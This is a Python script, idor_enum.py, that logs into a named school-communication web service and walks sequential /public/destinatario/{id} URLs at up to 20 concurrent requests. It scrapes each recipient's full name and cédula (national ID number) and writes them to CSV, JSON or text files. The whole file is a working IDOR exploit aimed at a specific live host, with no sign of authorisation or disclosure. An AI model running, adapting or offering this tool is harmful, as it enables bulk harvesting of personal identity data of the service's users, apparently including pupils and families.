#!/usr/bin/env python3
"""
idor_enum.py — authenticated IDOR enumerator for /public/destinatario/{id}/0/1

Modes:
  python idor_enum.py --inspect 245
  python idor_enum.py --start 1 --end 5000 --concurrency 20 --out results.json
"""

from __future__ import annotations

import argparse
import asyncio
import csv
import getpass
import json
import os
import re
import sys
import time
from collections import Counter
from dataclasses import dataclass, asdict
from pathlib import Path
from typing import Iterable
from urllib.parse import urljoin

import aiohttp
from aiohttp import ClientTimeout, ClientSession, CookieJar


# ---------------------------------------------------------------- brands (skip these)

BRANDS = {
    "runachay",
    "runachay - comunicación y gestión educativa",
    "comunicación y gestión educativa",
    "incidencia",
    "reporte",
    "escoja el parcial a generar:",
}


# ---------------------------------------------------------------- data model

@dataclass
class Hit:
    id: int
    url: str
    status: int
    length: int
    name: str = ""
    raw_name: str = ""
    name_source: str = ""
    cedula: str = ""
    snippet: str = ""

    def sort_key(self):
        return (self.name or "~", self.id)

    def line(self) -> str:
        """Canonical console line for this hit."""
        name = self.name or "<no name>"
        ci = self.cedula or "N/A"
        return (
            f"{{+}} Found User: {name} "
            f"Stade: {self.status} {_reason(self.status)} "
            f"CI: {ci} "
            f"URL: {self.url}"
        )


_HTTP_REASONS = {
    200: "OK", 201: "Created", 202: "Accepted", 204: "No Content",
    301: "Moved Permanently", 302: "Found", 303: "See Other",
    304: "Not Modified", 307: "Temporary Redirect", 308: "Permanent Redirect",
    400: "Bad Request", 401: "Unauthorized", 403: "Forbidden",
    404: "Not Found", 405: "Method Not Allowed", 409: "Conflict",
    410: "Gone", 429: "Too Many Requests",
    500: "Internal Server Error", 502: "Bad Gateway",
    503: "Service Unavailable", 504: "Gateway Timeout",
}


def _reason(status: int) -> str:
    return _HTTP_REASONS.get(status, "")


# ---------------------------------------------------------------- name extraction

NAME_PATTERNS: list[tuple[str, re.Pattern[str]]] = [
    ("bet-nombre",
     re.compile(
         r'<div[^>]*class=["\'][^"\']*bet-nombre[^"\']*["\'][^>]*>\s*<strong[^>]*>(.*?)</strong>',
         re.I | re.S,
     )),
    ("json-completo",
     re.compile(r'"(?:nombre_completo|nombreCompleto|full_name|fullName)"\s*:\s*"([^"]{2,120})"', re.I)),
    ("json-nombre",
     re.compile(r'"(?:nombre|name|fullname|nombres|apellidos|razon_social|destinatario)"\s*:\s*"([^"]{2,120})"', re.I)),
    ("data-nombre",
     re.compile(r'data-(?:nombre|name)=["\']([^"\']{2,120})["\']', re.I)),
    ("name-input",
     re.compile(r'name=["\'](?:nombre|name|fullname|destinatario|razon_social|nombres?|apellidos?)[^"\']*["\'][^>]*value=["\']([^"\']{2,120})["\']', re.I)),
    ("modal-title",
     re.compile(r'<[^>]*class=["\'][^"\']*modal-title[^"\']*["\'][^>]*>\s*([^<]{2,120}?)\s*<', re.I)),
    ("class-nombre",
     re.compile(r'class=["\'][^"\']*nombre[^"\']*["\'][^>]*>\s*([^<]{2,120}?)\s*<', re.I)),
    ("class-user",
     re.compile(r'class=["\'][^"\']*(?:user|usuario|destinat|destinatario|persona)[^"\']*["\'][^>]*>\s*([^<]{2,120}?)\s*<', re.I)),
    ("h1", re.compile(r'<h1[^>]*>\s*([^<]{2,120}?)\s*</h1>', re.I)),
    ("h2", re.compile(r'<h2[^>]*>\s*([^<]{2,120}?)\s*</h2>', re.I)),
    ("h3", re.compile(r'<h3[^>]*>\s*([^<]{2,120}?)\s*</h3>', re.I)),
    ("og:title",
     re.compile(r'<meta[^>]+property=["\']og:title["\'][^>]+content=["\']([^"\']{2,120})["\']', re.I)),
    ("title",
     re.compile(r'<title[^>]*>\s*([^<]{2,120}?)\s*</title>', re.I)),
]

TAG_RE = re.compile(r'<[^>]+>')
JUNK_SUFFIX = re.compile(r'\s*[-|–—]\s*.*$')
HAS_LETTER = re.compile(r'[A-Za-zÀ-ÿ]')
WS_COLLAPSE = re.compile(r'\s+')

NOMBRES_RE = re.compile(r'<strong>\s*Nombres?\s*:\s*</strong>\s*([^<]{2,80})', re.I)
APELLIDOS_RE = re.compile(r'<strong>\s*Apellidos?\s*:\s*</strong>\s*([^<]{2,80})', re.I)
CEDULA_RE = re.compile(r'<strong>\s*C[eé]dula(?:\s*/\s*RUC)?\s*:\s*</strong>\s*([0-9A-Za-z\-]{5,20})', re.I)


def clean_name(raw: str) -> str:
    if not raw:
        return ""
    s = TAG_RE.sub(" ", raw)
    s = WS_COLLAPSE.sub(" ", s.strip())
    s = s.strip(" -|·•»><")
    s = JUNK_SUFFIX.sub("", s).strip()
    return s


def is_brand(name: str, brands: set[str]) -> bool:
    return name.strip().lower() in brands


def extract_nombre_apellidos(html: str) -> str:
    mn = NOMBRES_RE.search(html)
    ma = APELLIDOS_RE.search(html)
    if not (mn and ma):
        return ""
    nombres = WS_COLLAPSE.sub(" ", mn.group(1)).strip(" ,.;:-")
    apellidos = WS_COLLAPSE.sub(" ", ma.group(1)).strip(" ,.;:-")
    if not nombres or not apellidos:
        return ""
    return f"{apellidos} {nombres}".strip()


def extract_cedula(html: str) -> str:
    m = CEDULA_RE.search(html)
    return m.group(1).strip() if m else ""


def extract_name(html: str, brands: set[str] | None = None) -> tuple[str, str, str]:
    if brands is None:
        brands = BRANDS
    for label, pat in NAME_PATTERNS:
        for m in pat.finditer(html):
            raw = m.group(1).strip()
            if not HAS_LETTER.search(raw):
                continue
            cleaned = clean_name(raw)
            if not cleaned or not HAS_LETTER.search(cleaned):
                continue
            if is_brand(cleaned, brands):
                continue
            return cleaned, raw, label
    combined = extract_nombre_apellidos(html)
    if combined and not is_brand(combined, brands):
        return combined, combined, "nombres+apellidos"
    for label, pat in NAME_PATTERNS:
        m = pat.search(html)
        if not m:
            continue
        raw = m.group(1).strip()
        cleaned = clean_name(raw)
        if cleaned and HAS_LETTER.search(cleaned):
            return cleaned, raw, label
    return "", "", ""


def make_snippet(html: str, n: int = 200) -> str:
    text = TAG_RE.sub(" ", html)
    text = WS_COLLAPSE.sub(" ", text).strip()
    return text[:n]


# ---------------------------------------------------------------- detection

class Detector:
    ERROR_MARKERS = (
        "not found", "no encontrado", "no existe", "no encontrada",
        "404", "error", "does not exist", "invalid", "no disponible",
        "destinatario no", "usuario no", "perfil no", "acceso denegado",
        "unauthorized", "forbidden",
    )
    POSITIVE_MARKERS = (
        "destinatario", "perfil", "nombre", "usuario",
        "bienvenido", "bienvenida", "datos",
    )

    def __init__(self, baseline_len: int | None = None, baseline_status: int = 200):
        self.baseline_len = baseline_len
        self.baseline_status = baseline_status

    def is_hit(self, status: int, body: str) -> bool:
        low = body.lower()
        if not (200 <= status < 300):
            return False
        if any(m in low for m in self.ERROR_MARKERS) and len(body) < 2000:
            return False
        if self.baseline_len is not None and abs(len(body) - self.baseline_len) <= 5:
            return False
        if any(m in low for m in self.POSITIVE_MARKERS):
            return True
        return len(body) > 2000


# ---------------------------------------------------------------- login helpers

def prompt_credentials(args=None) -> dict:
    user = getattr(args, "user", "") or ""
    password = getattr(args, "password", "") or ""
    auto = bool(getattr(args, "auto_fill", False))
    if auto and user and password:
        print("[*] Using credentials supplied via --user/--password", file=sys.stderr)
        return {"username": user, "password": password,
                "totp": os.environ.get("RC_TOTP", "")}
    print("\n=== LOGIN ===", file=sys.stderr)
    username = (user or input("username/email: ").strip())
    pw = (password or getpass.getpass("password: "))
    totp = input("TOTP code (leave blank if none): ").strip()
    return {"username": username, "password": pw, "totp": totp}


def detect_login_form(html: str) -> dict | None:
    form_re = re.compile(r'<form[^>]*>.*?</form>', re.I | re.S)
    input_re = re.compile(
        r'<input[^>]*?(?:name|id)=["\']([^"\']+)["\'][^>]*?(?:type=["\']([^"\']+)["\'])?[^>]*>',
        re.I,
    )
    for fm in form_re.finditer(html):
        block = fm.group(0)
        action_m = re.search(r'action=["\']([^"\']*)["\']', block, re.I)
        method_m = re.search(r'method=["\']([^"\']*)["\']', block, re.I)
        method = (method_m.group(1) if method_m else "post").lower()
        action = action_m.group(1) if action_m else ""
        fields: list[tuple[str, str]] = []
        for im in input_re.finditer(block):
            fields.append((im.group(1), (im.group(2) or "text").lower()))
        if any(t == "password" for _, t in fields):
            return {"action": action, "method": method, "fields": fields}
    return None


async def login(
    session: ClientSession,
    login_url: str,
    username: str,
    password: str,
    totp: str,
    username_field: str | None,
    password_field: str | None,
    totp_field: str | None,
    json_body: bool,
    verify_url: str,
) -> bool:
    print(f"[*] GET {login_url}", file=sys.stderr)
    async with session.get(login_url) as resp:
        page = await resp.text(errors="replace")
        print(f"[*] login page status={resp.status} len={len(page)}", file=sys.stderr)

    form = detect_login_form(page)
    if form:
        print(
            f"[*] form: action={form['action']!r} method={form['method']} "
            f"fields={[f[0] for f in form['fields']]}",
            file=sys.stderr,
        )
        uf = username_field or next(
            (n for n, t in form["fields"] if t in ("email", "text")), None
        )
        pf = password_field or next(
            (n for n, t in form["fields"] if t == "password"), None
        )
        tf = totp_field or next(
            (n for n, t in form["fields"] if "otp" in n.lower() or "code" in n.lower()),
            None,
        )
    else:
        uf = username_field or "username"
        pf = password_field or "password"
        tf = totp_field or "totp"
        print(f"[!] no form detected; using {uf}/{pf}", file=sys.stderr)

    if not uf or not pf:
        print("[!] could not determine field names", file=sys.stderr)
        return False

    payload = {uf: username, pf: password}
    if totp and tf:
        payload[tf] = totp

    post_url = login_url
    if form and form["action"]:
        post_url = form["action"]
        if post_url.startswith("/"):
            post_url = urljoin(login_url, post_url)

    print(f"[*] POST {post_url} as {'json' if json_body else 'form'}", file=sys.stderr)
    if json_body:
        async with session.post(post_url, json=payload, allow_redirects=True) as resp:
            body = await resp.text(errors="replace")
            status = resp.status
            final = str(resp.url)
    else:
        async with session.post(post_url, data=payload, allow_redirects=True) as resp:
            body = await resp.text(errors="replace")
            status = resp.status
            final = str(resp.url)

    print(f"[*] login POST status={status} final={final} len={len(body)}", file=sys.stderr)

    async with session.get(verify_url) as resp:
        vbody = await resp.text(errors="replace")
        vstatus = resp.status
        vfinal = str(resp.url)

    print(f"[*] verify: status={vstatus} final={vfinal} len={len(vbody)}", file=sys.stderr)

    low = vbody.lower()
    if vstatus >= 400:
        return False
    if "login" in vfinal.lower() or "signin" in vfinal.lower():
        return False
    if "iniciar sesión" in low or "ingresar" in low or "sign in" in low:
        return False

    return True


# ---------------------------------------------------------------- inspect mode

def inspect_html(body: str, id_: int) -> None:
    out = Path(f"page_{id_}.html")
    out.write_text(body, encoding="utf-8")
    print(f"[*] saved full HTML → {out}", file=sys.stderr)

    probes = {
        "bet-nombre":   re.findall(r'<div[^>]*class=["\'][^"\']*bet-nombre[^"\']*["\'][^>]*>\s*<strong[^>]*>(.*?)</strong>', body, re.I | re.S),
        "modal-title":  re.findall(r'<[^>]*class=["\'][^"\']*modal-title[^"\']*["\'][^>]*>\s*([^<]{2,120}?)\s*<', body, re.I),
        "h1-h6":        re.findall(r'<h[1-6][^>]*>\s*([^<]{2,120}?)\s*</h[1-6]>', body, re.I),
        "data-nombre":  re.findall(r'data-(?:nombre|name)=["\']([^"\']{2,120})["\']', body, re.I),
        "name-input":   re.findall(r'name=["\'](?:nombre|name|fullname|destinatario|razon_social|nombres?|apellidos?)[^"\']*["\'][^>]*value=["\']([^"\']{2,120})["\']', body, re.I),
        "class-nombre": re.findall(r'class=["\'][^"\']*nombre[^"\']*["\'][^>]*>\s*([^<]{2,120}?)\s*<', body, re.I),
        "class-user":   re.findall(r'class=["\'][^"\']*(?:user|usuario|destinat|destinatario|persona)[^"\']*["\'][^>]*>\s*([^<]{2,120}?)\s*<', body, re.I),
        "json-nombre":  re.findall(r'"(?:nombre|name|fullname|nombres|apellidos|razon_social|destinatario)"\s*:\s*"([^"]{2,120})"', body, re.I),
        "json-completo": re.findall(r'"(?:nombre_completo|nombreCompleto|full_name|fullName)"\s*:\s*"([^"]{2,120})"', body, re.I),
        "aria-label":   re.findall(r'aria-label=["\']([^"\']{2,120})["\']', body, re.I),
        "title-attr":   re.findall(r'title=["\']([^"\']{2,120})["\']', body, re.I),
    }

    print("\n=== CANDIDATE NAME CONTAINERS ===", file=sys.stderr)
    seen: set[str] = set()
    for label, vals in probes.items():
        cleaned = []
        for v in vals:
            v = clean_name(v)
            if not v or len(v) < 2:
                continue
            if is_brand(v, BRANDS):
                continue
            if v in seen:
                continue
            seen.add(v)
            cleaned.append(v)
        if cleaned:
            print(f"\n[{label}]", file=sys.stderr)
            for v in cleaned[:15]:
                print(f"    {v!r}", file=sys.stderr)

    combined = extract_nombre_apellidos(body)
    if combined:
        print(f"\n[nombres+apellidos]\n    {combined!r}", file=sys.stderr)

    ced = extract_cedula(body)
    if ced:
        print(f"\n[cedula]\n    {ced!r}", file=sys.stderr)


# ---------------------------------------------------------------- enumeration

async def fetch_one(
    session: ClientSession,
    sem: asyncio.Semaphore,
    url_template: str,
    uid: int,
    detector: Detector,
    brands: set[str],
    retries: int = 2,
    delay: float = 0.0,
) -> Hit | None:
    url = url_template.format(id=uid)
    async with sem:
        if delay:
            await asyncio.sleep(delay)
        for attempt in range(retries + 1):
            try:
                async with session.get(url, allow_redirects=True) as resp:
                    body = await resp.text(errors="replace")
                    status = resp.status
                    final_url = str(resp.url)
                if "login" in final_url.lower() or "signin" in final_url.lower():
                    raise RuntimeError("SESSION_EXPIRED")
                if not detector.is_hit(status, body):
                    return None
                name, raw_name, src = extract_name(body, brands)
                ced = extract_cedula(body)
                return Hit(
                    id=uid, url=final_url, status=status, length=len(body),
                    name=name, raw_name=raw_name, name_source=src,
                    cedula=ced, snippet=make_snippet(body),
                )
            except RuntimeError:
                raise
            except (aiohttp.ClientError, asyncio.TimeoutError) as e:
                if attempt < retries:
                    await asyncio.sleep(0.4 * (attempt + 1))
                    continue
                print(f"[!] id={uid} failed: {e}", file=sys.stderr)
        return None


async def calibrate_baseline(
    session: ClientSession, url_template: str, probe_ids: Iterable[int]
) -> Detector:
    lengths: list[int] = []
    statuses: list[int] = []
    for uid in probe_ids:
        url = url_template.format(id=uid)
        try:
            async with session.get(url, allow_redirects=True) as resp:
                body = await resp.text(errors="replace")
                lengths.append(len(body))
                statuses.append(resp.status)
        except Exception as e:
            print(f"[!] baseline probe {uid}: {e}", file=sys.stderr)
    if not lengths:
        return Detector()
    mode_len = max(set(lengths), key=lengths.count)
    mode_status = max(set(statuses), key=statuses.count)
    return Detector(baseline_len=mode_len, baseline_status=mode_status)


def filter_hits(hits: list[Hit], max_dup: int, brands: set[str]) -> tuple[list[Hit], set[str]]:
    brand_set = set(brands)
    counts = Counter(h.name for h in hits if h.name)
    for name, c in counts.items():
        if c > max_dup:
            brand_set.add(name)
    lower_set = {b.lower() for b in brand_set}
    kept = [h for h in hits if not (h.name and h.name.lower() in lower_set)]
    return kept, brand_set


def write_output(hits: list[Hit], out: str | None) -> None:
    if not out:
        return
    p = Path(out)
    if p.suffix.lower() == ".json":
        # JSON: keep full record + the canonical line for convenience
        records = []
        for h in hits:
            rec = asdict(h)
            rec["line"] = h.line()
            records.append(rec)
        p.write_text(
            json.dumps(records, ensure_ascii=False, indent=2),
            encoding="utf-8",
        )
    elif p.suffix.lower() == ".txt":
        # plain-text: one canonical line per hit
        p.write_text("\n".join(h.line() for h in hits) + ("\n" if hits else ""),
                     encoding="utf-8")
    else:
        with p.open("w", newline="", encoding="utf-8") as f:
            w = csv.writer(f)
            w.writerow(["line", "name", "id", "cedula", "status", "reason",
                        "length", "source", "raw_name", "url"])
            for h in hits:
                w.writerow([
                    h.line(), h.name, h.id, h.cedula, h.status,
                    _reason(h.status), h.length, h.name_source,
                    h.raw_name, h.url,
                ])
    print(f"[*] wrote {len(hits)} hits → {p}", file=sys.stderr)


async def run(args: argparse.Namespace) -> int:
    creds = prompt_credentials(args)
    brands = set(BRANDS) | set(args.brand or ())

    extra_headers = {
        "User-Agent": (
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
        ),
        "Accept": "text/html,application/xhtml+xml,*/*;q=0.8",
        "Accept-Language": "es-ES,es;q=0.9,en;q=0.8",
    }

    timeout = ClientTimeout(total=args.timeout)
    sem = asyncio.Semaphore(args.concurrency)
    connector = aiohttp.TCPConnector(limit=args.concurrency * 2, ttl_dns_cache=300)
    jar = CookieJar(unsafe=False)

    async with ClientSession(
        headers=extra_headers, timeout=timeout, connector=connector, cookie_jar=jar
    ) as session:
        ok = await login(
            session,
            login_url=args.login_url,
            username=creds["username"],
            password=creds["password"],
            totp=creds["totp"],
            username_field=args.username_field,
            password_field=args.password_field,
            totp_field=args.totp_field,
            json_body=args.json_login,
            verify_url=args.verify_url or args.base.format(id=args.start),
        )
        if not ok:
            print("[!] LOGIN FAILED — aborting.", file=sys.stderr)
            return 1
        print("[+] login OK", file=sys.stderr)

        if args.inspect is not None:
            url = args.base.format(id=args.inspect)
            print(f"[*] GET {url}", file=sys.stderr)
            async with session.get(url, allow_redirects=True) as resp:
                body = await resp.text(errors="replace")
                print(f"[*] status={resp.status} len={len(body)} final={resp.url}",
                      file=sys.stderr)
            inspect_html(body, args.inspect)
            return 0

        detector = Detector()
        if not args.no_calibrate:
            probes = [args.start - 1, 0, 999999, 9999999]
            detector = await calibrate_baseline(session, args.base, probes)
            print(
                f"[*] baseline: len={detector.baseline_len} status={detector.baseline_status}",
                file=sys.stderr,
            )

        ids = list(range(args.start, args.end + 1))
        total = len(ids)
        print(f"[*] enumerating {total} IDs, concurrency={args.concurrency}",
              file=sys.stderr)

        hits: list[Hit] = []
        done = 0
        t0 = time.monotonic()
        chunk = args.concurrency * 4

        for i in range(0, total, chunk):
            batch = ids[i:i + chunk]
            tasks = [
                fetch_one(session, sem, args.base, uid, detector, brands,
                          retries=args.retries, delay=args.delay)
                for uid in batch
            ]
            results = await asyncio.gather(*tasks, return_exceptions=True)

            for r in results:
                done += 1
                if isinstance(r, RuntimeError) and "SESSION_EXPIRED" in str(r):
                    print("[!] session expired mid-run — dumping so far.", file=sys.stderr)
                    hits.sort(key=lambda h: h.sort_key())
                    write_output(hits, args.out)
                    return 2
                if isinstance(r, Hit):
                    hits.append(r)
                    # ---- canonical output line
                    print(r.line(), file=sys.stderr)

            elapsed = time.monotonic() - t0
            rate = done / elapsed if elapsed > 0 else 0
            print(
                f"[*] progress {done}/{total}  hits={len(hits)}  {rate:.1f}/s",
                file=sys.stderr,
            )

    if args.dump_all:
        write_output(hits, args.dump_all)
        print(f"[*] dumped {len(hits)} pre-filter → {args.dump_all}", file=sys.stderr)

    kept, brand_set = filter_hits(hits, args.max_dup, brands)
    extra_brands = brand_set - set(BRANDS)
    if extra_brands:
        print(f"[*] filtered brand/template names: {sorted(extra_brands)}", file=sys.stderr)

    kept.sort(key=lambda h: h.sort_key())
    write_output(kept, args.out)

    print("\n=== A–Z RESULT ===", file=sys.stderr)
    if not kept:
        print("(no hits)", file=sys.stderr)
    for h in kept:
        print(h.line(), file=sys.stderr)

    return 0


# ---------------------------------------------------------------- CLI

def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(
        description="Authenticated IDOR enumerator for /public/destinatario/{id}/0/1"
    )
    p.add_argument("--login-url",
                   default="https://nuevoshorizontes.runacode.com/public/login")
    p.add_argument("--base",
                   default="https://nuevoshorizontes.runacode.com/public/destinatario/{id}/0/1")
    p.add_argument("--user", default=os.environ.get("RC_USER", ""),
                   help="username / cédula (skips interactive prompt when combined with --password)")
    p.add_argument("--password", default=os.environ.get("RC_PASS", ""),
                   help="password (skips interactive prompt when combined with --user)")
    p.add_argument("--auto-fill", action="store_true", default=True,
                   help="use --user/--password automatically (default)")
    p.add_argument("--no-auto-fill", dest="auto_fill", action="store_false",
                   help="always prompt interactively even if --user/--password supplied")
    p.add_argument("--username-field")
    p.add_argument("--password-field")
    p.add_argument("--totp-field")
    p.add_argument("--json-login", action="store_true")
    p.add_argument("--verify-url")
    p.add_argument("--start", type=int, default=1)
    p.add_argument("--end", type=int, default=10000)
    p.add_argument("--concurrency", type=int, default=20)
    p.add_argument("--delay", type=float, default=0.0)
    p.add_argument("--retries", type=int, default=2)
    p.add_argument("--timeout", type=float, default=15.0)
    p.add_argument("--out", help="output file (.csv, .json, or .txt)")
    p.add_argument("--no-calibrate", action="store_true")
    p.add_argument("--inspect", type=int, default=None,
                   help="fetch one ID and dump candidate name containers")
    p.add_argument("--brand", action="append", default=[],
                   help="extra brand name to filter (repeatable)")
    p.add_argument("--max-dup", type=int, default=3,
                   help="drop any extracted name appearing more than N times")
    p.add_argument("--dump-all", help="write pre-filter hits to this CSV/JSON/TXT")
    return p


def main() -> int:
    args = build_parser().parse_args()
    try:
        return asyncio.run(run(args))
    except KeyboardInterrupt:
        print("\n[!] interrupted", file=sys.stderr)
        return 130


if __name__ == "__main__":
    raise SystemExit(main())